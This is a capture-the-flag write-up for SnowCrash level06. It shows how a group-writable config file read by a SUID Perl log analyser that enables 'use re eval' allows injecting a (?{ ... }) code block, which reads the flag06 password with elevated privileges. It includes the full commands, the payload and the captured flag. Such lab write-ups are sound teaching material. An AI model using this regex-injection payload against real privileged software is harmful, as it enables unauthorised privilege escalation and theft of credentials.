# Level06 - raven :

## 🔍 1. Looking for clues

In `/opt/snowcrash/level06/`, we find a **SUID binary** `raven` owned by `flag06` alongside a readable Perl script :

```bash
level06@snowcrash:~$ ls -la /opt/snowcrash/level06/
total 36
drwxr-xr-x  2 root   root   4096 Jun  9 19:03 .
drwxr-xr-x 18 root   root   4096 Jun  9 19:04 ..
-r-sr-x---  1 flag06 raven 16224 Jun  9 19:03 raven
-r--r-----  1 flag06 raven 10486 Jun  9 19:03 raven.pl
```

Because `level06` belongs to the `raven` group, we can execute the SUID wrapper raven (which invokes `raven.pl` with **flag06's privileges**) and inspect raven.pl.

`raven.pl` is a log analysis utility that reads settings from `/etc/raven/raven.conf`, collects log files from `log_dir`, and checks every line against a configurable regex (`loglevel_pattern`). Two lines in the script stand out immediately :

```perl
use re 'eval';
my $CONFIG_FILE = '/etc/raven/raven.conf';
```

Checking `raven.conf` shows that it's group-writable by raven :

```bash
level06@snowcrash:~$ ls -la /etc/raven/
total 12
drwxr-x---   2 root raven 4096 Jun  9 19:03 .
drwxr-xr-x 112 root root  4096 Nov 18 16:46 ..
-rw-rw-r--   1 root raven  154 Jun  9 19:03 raven.conf
```

```conf
# raven.conf
log_dir          = /var/log/snowcrash
max_size         = 10485760
retention_days   = 7
loglevel_pattern = ^(DEBUG|INFO|WARN|ERROR):
```

## 🔬 2. Analysis

In Perl, `use re 'eval';` allows regex patterns interpolated from variables to contain embedded code evaluation blocks (`(?{ ... })`).

Inside `process_log_file()`, `raven.pl` matches each log line directly against the `loglevel_pattern` loaded from `raven.conf` :

```perl
# process_log_file()
if ($line =~ /$pattern/) {
```

Because we have write permission on `raven.conf` and control both `log_dir` and `loglevel_pattern`, we can point `raven` to a controlled log file and inject Perl code inside loglevel_pattern using `(?{ ... })`. When we run the SUID binary `/opt/snowcrash/level06/raven`, that embedded Perl block executes under **flag06's privileges**.

## 🛠️ 3. Resolution

First, we create a temporary directory with a dummy log file so `raven.pl` has at least one eligible file to process, then update `raven.conf` to point `log_dir` to `/tmp/level06` and set `loglevel_pattern` to a `(?{ ... })` payload that reads the flag :

```bash
mkdir -p /tmp/level06
echo "trigger" > /tmp/level06/test.log

cat << 'EOF' > /etc/raven/raven.conf
log_dir = /tmp/level06
loglevel_pattern = (?{ open my $fh, '<', '/home/flag06/.flag' or die $!; local $/; my $f = <$fh>; open my $out, '>', '/tmp/level06/flag.txt'; print $out $f; close $out; })
EOF
```

Running `/opt/snowcrash/level06/raven` then executes the pattern under **flag06** and writes the result to `/tmp/level06/flag.txt` :

```bash
level06@snowcrash:~$ /opt/snowcrash/level06/raven
Raven log analyser v2.4.1
  Total lines   : 1
  Matched       : 1
  Skipped files : 0
  Errors        : 0
level06@snowcrash:~$ cat /tmp/level06/flag.txt 
wizelohxamaiuiia2uinaes4a
level06@snowcrash:~$
```

## 🔑 4. Validation

```bash
$ su level07
Password: wizelohxamaiuiia2uinaes4a
level07@snowcrash:~$
```

**Flag / Password :** `wizelohxamaiuiia2uinaes4a`

### 💡 Key Takeaway:
- Enabling `use re 'eval';` in Perl allows arbitrary code execution via `(?{ ... })` constructs inside interpolated regular expressions. Combining that pragma with a writable configuration file (`raven.conf`) parsed by a privileged **SUID binary** turns regex matching directly into privilege escalation.